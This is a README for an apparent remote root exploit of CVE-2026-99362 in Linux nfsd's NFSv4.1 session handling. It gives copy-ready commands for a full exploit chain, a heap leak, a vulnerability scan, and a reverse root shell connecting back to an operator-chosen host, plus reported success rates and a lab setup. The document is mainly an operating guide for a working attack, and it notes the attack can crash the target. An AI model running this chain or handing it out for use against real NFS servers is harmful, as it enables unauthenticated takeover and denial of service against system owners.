# NFS2ROOT — CVE-2026-99362

Unauthenticated **root on a Linux NFSv4.1 server** (`nfsd` session-slot OOB)
over a single TCP connection to port 2049. Authorized targets only.

- Remote-only: the KASLR slide is voted from the leaked page. No kcore, no
  kallsyms, no SSH in any decision.
- Tested: Debian 11, `5.10.0-46-cloud-amd64`, KASLR + SLUB on, no KASAN.
- Measured: **5/5 root runs, 5.1–6.3 s**
  (`experiments/tf2_final_1.jsonl`, `experiments/tf2_merged2_{1..4}.jsonl`).

## Quick start

```sh
# reverse root shell (interactive, in this terminal)
# 198.51.100.7 = YOUR address, reachable from the target
./nfs2root.py 10.0.3.50 --shell-host 198.51.100.7 --shell-port 4444

# proof only: writes <export>/p as uid 0, prints EXPLOIT COMPLETE / ROOT
./nfs2root.py 10.0.3.50

# vulnerability scan (stage 1 only): sweep the OOB trigger, no root attempt
./nfs2root.py 10.0.3.50 scan
```

`--shell-host` must be an address the target can reach; the exploit listens on
`--shell-port` and relays the shell to you. Do not run `nc` on that port.
Add `--export /path` when the server exports anything other than
`/srv/nfs/shared`.

## Usage

```sh
./nfs2root.py <host> [port] [MODE] [options]
```

| Mode | What it does |
| --- | --- |
| `exploit` (default) | full chain, writes the proof file |
| `leak` | stage 1 only: forge a slot, dump the heap over NFS |
| `trigger` / `scan` | stage 1 only: sweep the OOB trigger |
| `slideonly` `march` `probe` `bigwin` | internal debug paths |

Defaults assume the export `/srv/nfs/shared` (helper `x`, proof `p`). For any
other server, give the export directory:

```sh
./nfs2root.py 10.0.3.50 --export /export/nfs
```

The harness then uploads the helper (`experiments/tf2_payload.sh`) to
`/export/nfs/x` over NFS, and the helper writes the proof next to itself. So
all you need is: NFSv4.1 on port 2049 and a **writable export**.

A successful run ends with a large `EXPLOIT COMPLETE` / `ROOT` banner and
`uid=0(root) … CapEff`. The console is compact by default; `--verbose` brings
back the research logs.

## Reverse shell

```sh
./nfs2root.py 10.0.3.50 --export /export/nfs \
  --shell-host 198.51.100.7 --shell-port 4444
```

`--shell-host` is the address the server can reach (your machine), and
`--shell-port` the local listener. Giving both is all it takes: the run listens
on that port, writes `<shell-host> <shell-port>` into the export (`.tf_shell`
next to the helper), the root helper reads it, connects back, and the exploit
drops you into the interactive root shell. The accepted `uid=0` shell is itself
the proof, so this works even when `p` cannot be read back yet (an NFSv4 OPEN
is refused during nfsd's 90 s grace after a reboot). No SSH, no separate `nc`,
no file to prepare on the server.

Caveat: the trigger can trip a `list_del` BUG in `nfsd4_conn_lost` that takes
down the only vCPU, so the shell may be short-lived. A surviving setup was
measured once (`experiments/tf2_s3_findings.md`); it is not the default.

## Lab

Reproducible QEMU + privileged LXC lab on the same kernel:

```sh
./lab/lab.sh up
./lab/lab.sh run --final
```

## Files

| File | Role |
| --- | --- |
| `nfs2root.py` | entry point (`exploit` / `leak` / `trigger`) |
| `experiments/tf2_endgame2.py` | the endgame it drives |
| `experiments/tf2_payload.sh` | helper uploaded to the export |
| `lab/` | reproducible lab (same kernel) |
| `experiments/legacy/` | pre-unification scripts, kept for old drivers |

## Limits

- Post-trigger cleanup: the `nfsd4_conn_lost` BUG can take the box down.
- Cross-VM attacker not solved.
- Heap/page allocation remains a lottery; the merged groom is what made it 5/5.

Deep notes: `experiments/tf2_writeup.md`,
`experiments/tf2_stability_findings.md`, `experiments/STATUS.md`.
